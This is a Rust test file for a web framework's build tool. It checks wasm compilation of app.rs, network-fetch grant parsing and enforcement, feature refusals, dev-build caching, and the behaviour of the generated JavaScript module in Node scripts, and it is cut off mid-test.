use super::*;
use crate::Build;
use exact_op::Verdict;
use serde_json::json;
use std::fs;
use std::path::Path;

const SIMPLE_CONTRACT: &str = r#"component App:
  resource greeting = greeting() as shape string
  view:
    text greeting
"#;

const SIMPLE_APP_RS: &str = r#"use exact_app::{Answering, App, Error, Table, Value};
use std::rc::Rc;

struct Simple;

exact_app::export!(Simple: greeting);

impl App for Simple {
    fn open(_: bool) -> Self {
        Simple
    }

    fn call(self: Rc<Self>, source: &str, args: Vec<Value>, _: Vec<Table>) -> Answering {
        let source = source.to_owned();
        Box::pin(async move {
            match (source.as_str(), &args[..]) {
                ("greeting", []) => Ok(Value::Text("hello from rust".into())),
                _ => Err(Error::code("E_ARGUMENTS", source)),
            }
        })
    }
}
"#;

const SIMPLE_MANIFEST: &str = r#"{"app":{"id":"dev.exact.testapp","name":"TestApp"}}"#;

fn write_app(
    dir: &Path,
    manifest: &str,
    contract: &str,
    app_rs: Option<&str>,
    app_ts: Option<&str>,
) {
    fs::create_dir_all(dir).unwrap();
    fs::write(dir.join("app.json"), manifest).unwrap();
    fs::write(dir.join("app.contract"), contract).unwrap();
    if let Some(rs) = app_rs {
        fs::write(dir.join("app.rs"), rs).unwrap();
    } else {
        let _ = fs::remove_file(dir.join("app.rs"));
    }
    if let Some(ts) = app_ts {
        fs::write(dir.join("app.ts"), ts).unwrap();
    } else {
        let _ = fs::remove_file(dir.join("app.ts"));
    }
}

fn check_diagnostics(app: &Path) -> Vec<exact_diag::Diagnostic> {
    let mut session = contract::CompileSession::default();
    crate::admission::check_session(&app.join("app.contract"), &mut session)
}

fn first_message(diags: &[exact_diag::Diagnostic]) -> String {
    diags.first().map(|d| d.message.clone()).unwrap_or_default()
}

#[test]
fn parse_fetch_grants_handles_valid_rules_and_refuses_local_network_and_bad_syntax() {
    let manifest = json!({
        "grants": [
            "clipboard.write",
            "net.fetch self",
            "net.fetch http://127.0.0.1:4799",
            "net.fetch https://api.example.com:443",
            "net.fetch https://*.example.com",
            "net.fetch https:"
        ]
    });
    let parsed = parse_fetch_grants(&manifest).expect("valid grants");
    assert_eq!(parsed.rules.len(), 5);
    assert_eq!(parsed.rules[0].target, RuleTarget::SelfOrigin);
    assert_eq!(parsed.rules[0].methods, None);
    assert_eq!(
        parsed.rules[1].target,
        RuleTarget::Origin("http://127.0.0.1:4799".into())
    );
    assert_eq!(
        parsed.rules[2].target,
        RuleTarget::Origin("https://api.example.com".into())
    );
    assert!(matches!(
        parsed.rules[3].target,
        RuleTarget::Subdomains { ref host, .. } if host == "example.com"
    ));
    assert_eq!(parsed.rules[4].target, RuleTarget::Scheme("https:".into()));
    assert_eq!(
        parsed.csp_origins,
        vec![
            "http://127.0.0.1:4799",
            "https://api.example.com",
            "https://*.example.com",
            "https:",
        ]
    );

    let local_err =
        parse_fetch_grants(&json!({"grants": ["net.fetch local-network"]})).unwrap_err();
    assert!(local_err.contains("local-network"), "{local_err}");

    let bad_self = parse_fetch_grants(&json!({"grants": ["net.fetch self bogus"]})).unwrap_err();
    assert!(bad_self.contains("net.fetch self"), "{bad_self}");

    assert!(parse_fetch_grants(&json!({"grants": ["net.fetch not-a-url"]})).is_err());
}

#[test]
fn check_wasm_accepts_valid_library_and_refuses_bad_imports_or_exports() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    write_app(
        &app,
        SIMPLE_MANIFEST,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        None,
    );
    let wasm = compile_wasm(&app, false, None, &mut Path::canonicalize).unwrap();
    check_wasm(&wasm).expect("valid compiled app.rs wasm");

    assert!(check_wasm(b"not wasm").is_err());

    // Minimal valid empty wasm module: fails memory count check.
    let empty_wasm = b"\x00asm\x01\x00\x00\x00";
    let err = check_wasm(empty_wasm).unwrap_err();
    assert!(err.contains("0 WebAssembly memories"), "{err}");

    // Module with one memory and disallowed import env.log: () -> ().
    let mut bad_import = vec![0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00];
    // Type section (id 1): 1 func type () -> ()
    bad_import.extend([1, 4, 1, 0x60, 0, 0]);
    // Import section (id 2): 1 import "env"."log" func type 0
    bad_import.extend([2, 11, 1, 3, b'e', b'n', b'v', 3, b'l', b'o', b'g', 0x00, 0]);
    // Memory section (id 5): 1 memory min 1
    bad_import.extend([5, 3, 1, 0x00, 1]);
    let err = check_wasm(&bad_import).unwrap_err();
    assert!(err.contains("env.log"), "{err}");

    // Module with one memory and no exports: fails required exports check.
    let mut missing_exports = vec![0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00];
    missing_exports.extend([5, 3, 1, 0x00, 1]);
    let err = check_wasm(&missing_exports).unwrap_err();
    assert!(err.contains("does not export `memory`"), "{err}");
}

#[test]
fn standalone_app_rs_builds_in_dev_and_release_without_app_ts_and_preloads_wasm() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({
        "app": { "id": "dev.exact.standalone", "name": "Standalone" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "host": {
            "web": {
                "csp": { "connect-src": ["https://extra.example"] }
            }
        }
    })
    .to_string();
    write_app(&app, &manifest, SIMPLE_CONTRACT, Some(SIMPLE_APP_RS), None);

    for (name, development) in [("dev", true), ("release", false)] {
        let out = temp.path().join(name);
        let env = crate::build(&Build {
            app: app.clone(),
            out: out.clone(),
            development,
            fragment: None,
        });
        assert_eq!(env.verdict, Verdict::Pass, "{name}: {env:?}");

        let html = fs::read_to_string(out.join("index.html")).unwrap();
        let assets: Vec<String> = fs::read_dir(out.join("assets"))
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        let wasm = assets
            .iter()
            .find(|n| n.starts_with("app.") && n.ends_with(".wasm"))
            .expect("content-addressed .wasm asset");
        let carrier = assets
            .iter()
            .find(|n| n.starts_with("exact-library.") && n.ends_with(".mjs"))
            .expect("content-addressed carrier asset");
        let entry = assets
            .iter()
            .find(|n| n.starts_with("app.") && n.ends_with(".mjs"))
            .expect("content-addressed entry module");

        let wasm_bytes = fs::read(out.join("assets").join(wasm)).unwrap();
        assert!(wasm_bytes.starts_with(b"\x00asm"));
        let entry_js = fs::read_to_string(out.join("assets").join(entry)).unwrap();
        assert!(entry_js.contains("compileStreaming"), "{entry_js}");
        assert!(entry_js.contains(wasm), "{entry_js}");
        assert!(entry_js.contains(carrier), "{entry_js}");

        if !development {
            assert!(
                html.contains(&format!(
                    r#"<link rel="preload" as="fetch" href="/assets/{wasm}" crossorigin>"#
                )),
                "{name} html missing wasm preload: {html}"
            );
            assert!(
                html.contains(&format!(
                    r#"<link rel="modulepreload" href="/assets/{carrier}">"#
                )),
                "{name} html missing carrier modulepreload: {html}"
            );
        }
        let policy = env.result["head_policies"]["index.html"]
            .as_str()
            .unwrap_or_default();
        assert!(policy.contains("'wasm-unsafe-eval'"), "{name}: {policy}");
        assert!(policy.contains("http://127.0.0.1:4799"), "{name}: {policy}");
    }

    let check = check_diagnostics(&app);
    assert!(check.is_empty(), "check_session failed: {check:?}");
}

#[test]
fn a_page_closes_the_library_of_a_login_that_ends() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let account = include_str!("../tests/auth-cookie/app.contract");
    let declare = "component Notebook:\n";
    assert!(account.contains(declare));
    let contract = account.replacen(
        declare,
        "component Notebook:\n  resource compiled = compiled() as shape string\n",
        1,
    );
    let manifest = include_str!("../tests/auth-cookie/app.json");
    let ts = "export function compiled(): string { return 'from ts'; }\n";
    let rs = SIMPLE_APP_RS.replace("greeting", "compiled");
    for (rs, ts, closes) in [(Some(rs.as_str()), None, 1), (None, Some(ts), 0)] {
        write_app(&app, manifest, &contract, rs, ts);
        let out = temp.path().join(closes.to_string());
        let built = crate::build(&Build {
            app: app.clone(),
            out: out.clone(),
            development: true,
            fragment: None,
        });
        assert_eq!(built.verdict, Verdict::Pass, "{built:?}");
        let html = fs::read_to_string(out.join("index.html")).unwrap();
        let fence = html.split_once("function accountFence(").unwrap().1;
        let fence = fence.split_once("function accountFenceTurn(").unwrap().0;
        assert_eq!(fence.matches("m['exact:close']?.()").count(), closes);
    }
}

#[test]
fn coexistence_partitions_sources_and_refuses_overlap_or_missing() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let contract = r#"component App:
  resource greeting = greeting() as shape string
  resource subtitle = subtitle() as shape string
  view:
    column:
      text greeting
      text subtitle
"#;
    let app_ts = "export function subtitle(): string { return 'from ts'; }\n";
    write_app(
        &app,
        SIMPLE_MANIFEST,
        contract,
        Some(SIMPLE_APP_RS),
        Some(app_ts),
    );

    let out = temp.path().join("ok");
    let env = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: true,
        fragment: None,
    });
    assert_eq!(env.verdict, Verdict::Pass, "{env:?}");
    let check = check_diagnostics(&app);
    assert!(check.is_empty(), "coexistence check failed: {check:?}");

    // Overlap: both app.ts and app.rs export `greeting`.
    let overlap_ts =
        "export function greeting(): string { return 'dup'; }\nexport function subtitle(): string { return 'from ts'; }\n";
    write_app(
        &app,
        SIMPLE_MANIFEST,
        contract,
        Some(SIMPLE_APP_RS),
        Some(overlap_ts),
    );
    let out_overlap = temp.path().join("overlap");
    let env = crate::build(&Build {
        app: app.clone(),
        out: out_overlap,
        development: true,
        fragment: None,
    });
    assert_eq!(env.verdict, Verdict::Findings);
    let msg = first_message(&env.findings);
    assert!(
        msg.contains("greeting") && msg.contains("both"),
        "expected overlap refusal naming greeting: {msg}"
    );
    let check_msg = first_message(&check_diagnostics(&app));
    assert!(
        check_msg.contains("greeting") && check_msg.contains("both"),
        "check overlap refusal: {check_msg}"
    );

    // Missing: neither app.ts nor app.rs exports `subtitle`.
    let missing_ts = "export function unrelated(): string { return 'x'; }\n";
    write_app(
        &app,
        SIMPLE_MANIFEST,
        contract,
        Some(SIMPLE_APP_RS),
        Some(missing_ts),
    );
    let out_missing = temp.path().join("missing");
    let env = crate::build(&Build {
        app: app.clone(),
        out: out_missing,
        development: true,
        fragment: None,
    });
    assert_eq!(env.verdict, Verdict::Findings);
    let msg = first_message(&env.findings);
    assert!(
        msg.contains("subtitle") && msg.contains("Neither"),
        "expected missing refusal naming subtitle: {msg}"
    );
    let check_msg = first_message(&check_diagnostics(&app));
    assert!(
        check_msg.contains("subtitle") && check_msg.contains("Neither"),
        "check missing refusal: {check_msg}"
    );

    // Standalone app.rs missing `subtitle`.
    write_app(&app, SIMPLE_MANIFEST, contract, Some(SIMPLE_APP_RS), None);
    let check_msg = first_message(&check_diagnostics(&app));
    assert!(
        check_msg.contains("subtitle"),
        "standalone missing refusal: {check_msg}"
    );
}

#[test]
fn refuses_unsupported_features_with_app_rs() {
    let temp = tempfile::tempdir().unwrap();

    // 1. delivery.json
    let app = temp.path().join("delivery");
    write_app(
        &app,
        SIMPLE_MANIFEST,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        None,
    );
    fs::write(app.join("delivery.json"), r#"{"version":1}"#).unwrap();
    let msg = first_message(&check_diagnostics(&app));
    assert!(msg.contains("delivery.json"), "delivery refusal: {msg}");
    let env = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-delivery"),
        development: true,
        fragment: None,
    });
    assert_eq!(env.verdict, Verdict::Findings);

    // 2. dataActor (without app.ts and with app.ts)
    let actor_manifest = json!({
        "app": { "id": "dev.exact.actor", "name": "Actor" },
        "dataActor": { "sources": ["greeting"] }
    })
    .to_string();
    let app = temp.path().join("actor");
    write_app(
        &app,
        &actor_manifest,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        None,
    );
    let msg = first_message(&check_diagnostics(&app));
    assert!(msg.contains("dataActor"), "dataActor refusal: {msg}");
    write_app(
        &app,
        &actor_manifest,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        Some("export function greeting(): string { return 'hi'; }\n"),
    );
    let msg = first_message(&check_diagnostics(&app));
    assert!(msg.contains("dataActor"), "dataActor+ts refusal: {msg}");

    // 3. rust.module
    let rust_mod_manifest = json!({
        "app": { "id": "dev.exact.rmod", "name": "RMod" },
        "rust": { "module": { "package": "demo" } }
    })
    .to_string();
    let app = temp.path().join("rust-mod");
    write_app(
        &app,
        &rust_mod_manifest,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        None,
    );
    let msg = first_message(&check_diagnostics(&app));
    assert!(msg.contains("rust.module"), "rust.module refusal: {msg}");

    // 4. modules: ["app-sources"]
    let owned_manifest = json!({
        "app": { "id": "dev.exact.owned", "name": "Owned" },
        "modules": ["app-sources"]
    })
    .to_string();
    let app = temp.path().join("owned");
    write_app(
        &app,
        &owned_manifest,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        None,
    );
    let msg = first_message(&check_diagnostics(&app));
    assert!(msg.contains("app-sources"), "app-sources refusal: {msg}");

    // 5. collection
    let collection_contract = r#"type Note = { id: string, title: string }
collection notes: Note key id origin:
  order (id)
component App:
  resource greeting = greeting() as shape string
  view:
    text greeting
"#;
    let app = temp.path().join("collection");
    write_app(
        &app,
        SIMPLE_MANIFEST,
        collection_contract,
        Some(SIMPLE_APP_RS),
        None,
    );
    let msg = first_message(&check_diagnostics(&app));
    assert!(msg.contains("collection"), "collection refusal: {msg}");

    // 6. render=build route reading app.rs resource
    let build_route_contract = r#"routes nav:
  home "/" render=build
component App:
  resource greeting = greeting() as shape string
  view:
    text greeting
"#;
    let app = temp.path().join("build-route");
    write_app(
        &app,
        SIMPLE_MANIFEST,
        build_route_contract,
        Some(SIMPLE_APP_RS),
        None,
    );
    let msg = first_message(&check_diagnostics(&app));
    assert!(
        msg.contains("build time") && msg.contains("greeting"),
        "render=build refusal: {msg}"
    );

    // 7. notfound render=build route NOT reading app.rs IS allowed alongside a client route!
    let client_plus_404 = r#"routes nav:
  home "/" render=client
  notfound render=build
component App:
  state n = 0
  resource greeting = greeting() as shape string
  action bump:
    n = n + 1
  view:
    column:
      if top(nav).name == "notfound":
        text "not found"
      else:
        text greeting
        button "Bump" press=bump
"#;
    let app = temp.path().join("client-plus-404");
    write_app(
        &app,
        SIMPLE_MANIFEST,
        client_plus_404,
        Some(SIMPLE_APP_RS),
        None,
    );
    let diags = check_diagnostics(&app);
    assert!(
        diags.is_empty(),
        "notfound render=build not reading app.rs should pass: {diags:?}"
    );

    // 8. snapshot web.url_states reading app.rs
    let snap_manifest = json!({
        "app": { "id": "dev.exact.snap", "name": "Snap" },
        "web": { "url_states": ["/"], "snapshots": {} }
    })
    .to_string();
    let app = temp.path().join("snapshot");
    write_app(
        &app,
        &snap_manifest,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        None,
    );
    let msg = first_message(&check_diagnostics(&app));
    assert!(
        msg.contains("Snapshot") && msg.contains("greeting"),
        "snapshot refusal: {msg}"
    );
}

#[test]
fn dev_session_caches_wasm_across_contract_edits_and_rebuilds_on_app_rs_edit() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    write_app(
        &app,
        SIMPLE_MANIFEST,
        SIMPLE_CONTRACT,
        Some(SIMPLE_APP_RS),
        None,
    );

    let mut session = crate::DevSession::default();
    let build = |session: &mut crate::DevSession, name: &str| {
        crate::build_dev(
            &Build {
                app: app.clone(),
                out: temp.path().join(name),
                development: true,
                fragment: None,
            },
            session,
        )
    };

    let first = build(&mut session, "b1");
    assert_eq!(first.verdict, Verdict::Pass, "{first:?}");
    assert_eq!(session.app_code_builds(), 1);
    let wasm1: String = fs::read_dir(temp.path().join("b1/assets"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .find(|n| n.ends_with(".wasm"))
        .unwrap();

    // Edit app.contract only -> app.rs must not recompile.
    let edited_contract = SIMPLE_CONTRACT.replace(
        "text greeting",
        "column:\n      text greeting\n      text \"extra\"",
    );
    fs::write(app.join("app.contract"), &edited_contract).unwrap();
    let second = build(&mut session, "b2");
    assert_eq!(second.verdict, Verdict::Pass, "{second:?}");
    assert_eq!(session.app_code_builds(), 1);

    // Broken contract then fixed contract -> cache is preserved.
    fs::write(
        app.join("app.contract"),
        "component Broken:\n  view:\n    ???\n",
    )
    .unwrap();
    let broken = build(&mut session, "b3");
    assert_eq!(broken.verdict, Verdict::Findings);
    fs::write(app.join("app.contract"), &edited_contract).unwrap();
    let recovered = build(&mut session, "b4");
    assert_eq!(recovered.verdict, Verdict::Pass, "{recovered:?}");
    assert_eq!(session.app_code_builds(), 1);

    // Edit app.rs -> recompiles and changes content-addressed .wasm filename.
    let edited_rs = SIMPLE_APP_RS.replace("hello from rust", "edited in rust");
    fs::write(app.join("app.rs"), &edited_rs).unwrap();
    let fifth = build(&mut session, "b5");
    assert_eq!(fifth.verdict, Verdict::Pass, "{fifth:?}");
    assert_eq!(session.app_code_builds(), 2);
    let wasm5: String = fs::read_dir(temp.path().join("b5/assets"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .find(|n| n.ends_with(".wasm"))
        .unwrap();
    assert_ne!(wasm1, wasm5);

    // Edit a file that app.rs includes -> recompiles too.
    let with_part = format!("{edited_rs}\nconst _: &str = include_str!(\"part.txt\");\n");
    fs::write(app.join("app.rs"), &with_part).unwrap();
    for (part, builds, out) in [("one", 3, "b7"), ("two", 4, "b8"), ("two", 4, "b9")] {
        fs::write(app.join("part.txt"), part).unwrap();
        let out = build(&mut session, out);
        assert_eq!(out.verdict, Verdict::Pass, "{out:?}");
        assert_eq!(session.app_code_builds(), builds, "{part}");
    }

    // Compiler error in app.rs -> refused with web.app-code diagnostic ID.
    fs::write(
        app.join("app.rs"),
        "exact_app::export!(Broken: greeting);\nfn bad() { let x: u32 = \"nope\"; }\n",
    )
    .unwrap();
    let err = build(&mut session, "b6");
    assert_eq!(err.verdict, Verdict::Findings);
    assert_eq!(err.findings[0].id, crate::diagnostic::APP_CODE.name);
}

#[test]
fn generated_module_round_trips_all_types_and_maps_shape_and_unknown_failures() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({
        "app": { "id": "dev.exact.types", "name": "Types" },
        "grants": ["net.fetch http://allowed.test"]
    })
    .to_string();
    let contract = r#"type Pair = { label: string, count: number }
type Bundle = {
  n: number,
  b: bool,
  s: string,
  opt: string?,
  items: number[],
  pair: Pair,
}

type Odd = { __proto__: string }

component App:
  state flag = true
  state textVal = "hi"
  state optVal: string? = some("opt")
  state nums: number[] = [1, 2]
  resource pairVal = makePair() as shape Pair
  resource oddVal = odd() as shape Odd
  resource echoed = echo(42, flag, textVal, optVal, nums, pairVal) as shape Bundle
  mutation wrongShape as shape number
  mutation slowWrite as shape string
  mutation crashNow as shape string
  mutation blockedNet as shape string
  action runBad:
    send wrongShape = badShape()
  action runWrite:
    send slowWrite = writeSlow()
  action runCrash:
    send crashNow = crash()
  action runBlocked:
    send blockedNet = blocked()
  view:
    text echoed.s
"#;
    let app_rs = r#"use exact_app::{http, Answering, App, Error, Table, Value};
use std::rc::Rc;

struct TypesApp;

exact_app::export!(TypesApp: makePair, odd, echo, badShape, writeSlow, crash, blocked);

impl App for TypesApp {
    fn open(_: bool) -> Self {
        TypesApp
    }

    fn call(self: Rc<Self>, source: &str, args: Vec<Value>, _: Vec<Table>) -> Answering {
        let source = source.to_owned();
        Box::pin(async move {
            match (source.as_str(), &args[..]) {
                ("makePair", []) => Ok(Value::Record(vec![
                    Value::Text("init".into()),
                    Value::Number(1.0),
                ])),
                ("odd", []) => Ok(Value::Record(vec![Value::Text("own".into())])),
                ("echo", [n, b, s, opt, items, pair]) => Ok(Value::Record(vec![
                    n.clone(),
                    b.clone(),
                    s.clone(),
                    opt.clone(),
                    items.clone(),
                    pair.clone(),
                ])),
                ("badShape", []) => Ok(Value::Text("not a number".into())),
                ("writeSlow", []) => {
                    let reply = http::post("http://allowed.test/write", "payload")
                        .send()
                        .await?;
                    Ok(Value::Text(format!(
                        "{}:{}",
                        reply.status,
                        String::from_utf8_lossy(&reply.body)
                    )))
                }
                ("crash", []) => panic!("boom"),
                ("blocked", []) => {
                    let _ = http::get("http://denied.test/secret").send().await?;
                    Ok(Value::Text("unreachable".into()))
                }
                _ => Err(Error::code("E_ARGUMENTS", source)),
            }
        })
    }
}
"#;
    write_app(&app, &manifest, contract, Some(app_rs), None);

    let out = temp.path().join("out");
    let env = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: true,
        fragment: None,
    });
    assert_eq!(env.verdict, Verdict::Pass, "{env:?}");

    let assets = out.join("assets");
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let name = p.file_name().unwrap().to_string_lossy();
            name.starts_with("app.") && name.ends_with(".mjs")
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();

    let module = build_module(
        &contract::compile(contract).unwrap(),
        &[
            "makePair".into(),
            "odd".into(),
            "echo".into(),
            "badShape".into(),
            "writeSlow".into(),
            "crash".into(),
            "blocked".into(),
        ],
        fs::read(&wasm).unwrap(),
        &parse_fetch_grants(&serde_json::from_str(&manifest).unwrap()).unwrap(),
        true,
        "account",
    )
    .unwrap();
    for (path, bytes) in &module.assets {
        fs::write(out.join(path), bytes).unwrap();
    }
    let account = out.join(&module.asset_path);

    let script = format!(
        r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';

const wasmBytes = readFileSync({wasm_path});
let writeCount = 0;
let deniedHits = 0;
let releaseWrite = null;
let holdFile = null;
let leave = null;
globalThis.addEventListener = (name, listener) => {{ if (name === 'pagehide') leave = listener; }};
const limit = (promise) => {{
  let timer;
  const late = new Promise((_, reject) => {{ timer = setTimeout(() => reject(new Error('no answer')), 5000); }});
  return Promise.race([promise, late]).finally(() => clearTimeout(timer));
}};
const said = (promise) => limit(promise).then((value) => 'answer ' + value, (e) => e.code ?? e.message);
const same = (got, want) => {{ if (got !== want) throw new Error('expected ' + want + ', got ' + got); }};
let notifyWrite = null;
const waitWrite = (expected) =>
  writeCount >= expected
    ? Promise.resolve()
    : new Promise((resolve, reject) => {{
        const timer = setTimeout(() => reject(new Error('timed out waiting for write ' + expected)), 5000);
        notifyWrite = () => {{
          if (writeCount >= expected) {{
            clearTimeout(timer);
            notifyWrite = null;
            resolve();
          }}
        }};
      }});

globalThis.fetch = async (input, init = {{}}) => {{
  const url = String(input);
  if (url.endsWith('.wasm')) {{
    await holdFile;
    return new Response(wasmBytes, {{
      status: 200,
      headers: {{ 'Content-Type': 'application/wasm' }},
    }});
  }}
  if (url.startsWith('http://denied.test/')) {{
    deniedHits++;
    return new Response('should never happen', {{ status: 200 }});
  }}
  if (url === 'http://allowed.test/write') {{
    writeCount++;
    if (init.redirect !== 'error') throw new Error('a redirect could leave the grants');
    notifyWrite?.();
    return await new Promise((resolve, reject) => {{
      init.signal?.addEventListener('abort', () => reject(new Error('aborted')));
      releaseWrite = () => resolve(new Response('ok', {{ status: 201 }}));
    }});
  }}
  throw new Error('unexpected fetch: ' + url);
}};

const mod = await import(pathToFileURL({entry_path}).href);

// 1. Round-trip all Plan value types (some + none).
const r1 = await mod.echo(-3.5, true, 'héllo', 'present', [10, 20.5], {{ label: 'k', count: 7 }});
if (JSON.stringify(r1) !== JSON.stringify({{ n: -3.5, b: true, s: 'héllo', opt: 'present', items: [10, 20.5], pair: {{ label: 'k', count: 7 }} }})) {{
  throw new Error('r1 mismatch: ' + JSON.stringify(r1));
}}
const r2 = await mod.echo(0, false, '', null, [], {{ label: '', count: 0 }});
if (JSON.stringify(r2) !== JSON.stringify({{ n: 0, b: false, s: '', opt: null, items: [], pair: {{ label: '', count: 0 }} }})) {{
  throw new Error('r2 mismatch: ' + JSON.stringify(r2));
}}

// 2. Shape mismatch fails with code === 'shape'.
let shapeErr = null;
try {{
  await mod.badShape();
}} catch (e) {{
  shapeErr = e;
}}
if (!shapeErr || shapeErr.code !== 'shape') {{
  throw new Error('expected shape error, got ' + JSON.stringify({{ code: shapeErr?.code, msg: shapeErr?.message }}));
}}

// 3. Denied origin fails with E_NETWORK without touching network.
let netErr = null;
try {{
  await mod.blocked();
}} catch (e) {{
  netErr = e;
}}
if (!netErr || netErr.code !== 'E_NETWORK' || deniedHits !== 0) {{
  throw new Error('expected E_NETWORK without network hit, got ' + JSON.stringify({{ code: netErr?.code, deniedHits }}));
}}

// 4. Panic between a write and its reply -> E_UNKNOWN, one write, next call works.
const firstWrite = waitWrite(1);
const pending = mod.writeSlow();
await firstWrite;
if (writeCount !== 1) throw new Error('expected 1 write before crash, got ' + writeCount);
const crashPromise = mod.crash().catch((e) => e);
let writeErr = null;
try {{
  await pending;
}} catch (e) {{
  writeErr = e;
}}
await crashPromise;
if (!writeErr || writeErr.code !== 'E_UNKNOWN') {{
  throw new Error('expected E_UNKNOWN after panic, got ' + JSON.stringify({{ code: writeErr?.code, msg: writeErr?.message }}));
}}
if (writeCount !== 1) {{
  throw new Error('expected exactly 1 write, got ' + writeCount);
}}

// 5. Next call after panic reopens the library and works cleanly.
const after = await mod.echo(9, true, 'recovered', null, [1], {{ label: 'ok', count: 1 }});
if (after.s !== 'recovered') throw new Error('recovery call failed: ' + JSON.stringify(after));

// 6. Subsequent write succeeds once server answers.
const secondWrite = waitWrite(2);
const nextWrite = mod.writeSlow();
await secondWrite;
releaseWrite();
const reply = await nextWrite;
if (reply !== '201:ok') throw new Error('expected 201:ok, got ' + reply);

// 7. A field with the name of an accessor is a field.
const odd = await mod.odd();
if (!Object.hasOwn(odd, '__proto__') || odd['__proto__'] !== 'own') throw new Error('lost a field');

// 8. A page that the browser keeps for Back keeps its library. One that it drops does not.
const third = waitWrite(3);
const kept = said(mod.writeSlow());
await third;
leave({{ persisted: true }});
releaseWrite();
same(await kept, 'answer 201:ok');
const fourth = waitWrite(4);
const dropped = said(mod.writeSlow());
await fourth;
leave({{ persisted: false }});
same(await dropped, 'E_UNKNOWN');

// 9. A login that ends takes its requests with it, and its functions reach no later library.
const accounts = await import(pathToFileURL({account_path}).href);
const first = accounts.create();
const fifth = waitWrite(5);
const theirs = said(first.writeSlow());
await fifth;
first['exact:close']();
same(await theirs, 'E_UNKNOWN');
same(await said(first.odd().then(() => 'ran')), 'the session closed');
const second = accounts.create();
if (!Object.hasOwn(await second.odd(), '__proto__')) throw new Error('no library for the next login');

// 10. A call that still waits for the file sends nothing after the page closed.
let fileArrives;
holdFile = new Promise((resolve) => {{ fileArrives = resolve; }});
const late = await import(pathToFileURL({entry_path}).href + '?late');
const waiting = said(late.writeSlow());
late['exact:close']();
fileArrives();
same(await waiting, 'the session closed');
same(writeCount, 5);
console.log('ALL_OK');
"#,
        wasm_path = serde_json::to_string(&wasm.to_string_lossy().as_ref()).unwrap(),
        entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
        account_path = serde_json::to_string(&account.to_string_lossy().as_ref()).unwrap(),
    );
    let output = crate::tests::run_js(&script);
    assert_eq!(String::from_utf8_lossy(&output).trim(), "ALL_OK");
}

#[test]
fn generated_module_sends_headers_reads_reply_headers_and_refuses_forbidden_headers() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({
        "app": { "id": "dev.exact.headers", "name": "Headers" },
        "grants": ["net.fetch http://allowed.test"]
    })
    .to_string();
    let contract = r#"type Sent = { status: number, body: string, etag: string, location: string }

component App:
  mutation putItem as shape Sent
  action go:
    send putItem = put("PUT", "Authorization", "Bearer tok", "payload")
  view:
    text "ok"
"#;
    let app_rs = r#"use exact_app::{http, Answering, App, Error, Table, Value};
use std::rc::Rc;

struct HeadersApp;

exact_app::export!(HeadersApp: put);

impl App for HeadersApp {
    fn open(_: bool) -> Self {
        HeadersApp
    }

    fn call(self: Rc<Self>, source: &str, args: Vec<Value>, _: Vec<Table>) -> Answering {
        let source = source.to_owned();
        Box::pin(async move {
            match (source.as_str(), &args[..]) {
                (
                    "put",
                    [Value::Text(method), Value::Text(name), Value::Text(value), Value::Text(body)],
                ) => {
                    let reply = http::request(method.as_str(), "http://allowed.test/item")
                        .header(name.as_str(), value.as_str())
                        .header("X-Tag", "a")
                        .header("X-Tag", "b")
                        .body(body.as_str())
                        .send()
                        .await?;
                    let etag = reply.header("ETAG").unwrap_or("").to_owned();
                    let location = reply.header("location").unwrap_or("").to_owned();
                    let body = String::from_utf8_lossy(&reply.body).into_owned();
                    Ok(Value::Record(vec![
                        Value::Number(f64::from(reply.status)),
                        Value::Text(body),
                        Value::Text(etag),
                        Value::Text(location),
                    ]))
                }
                _ => Err(Error::code("E_ARGUMENTS", source)),
            }
        })
    }
}
"#;
    write_app(&app, &manifest, contract, Some(app_rs), None);

    let out = temp.path().join("out");
    let env = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: true,
        fragment: None,
    });
    assert_eq!(env.verdict, Verdict::Pass, "{env:?}");

    let assets = out.join("assets");
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let name = p.file_name().unwrap().to_string_lossy();
            name.starts_with("app.") && name.ends_with(".mjs")
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();

    let script = format!(
        r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';

const wasmBytes = readFileSync({wasm_path});
const seen = [];

globalThis.fetch = async (input, init = {{}}) => {{
  const url = String(input);
  if (url.endsWith('.wasm')) {{
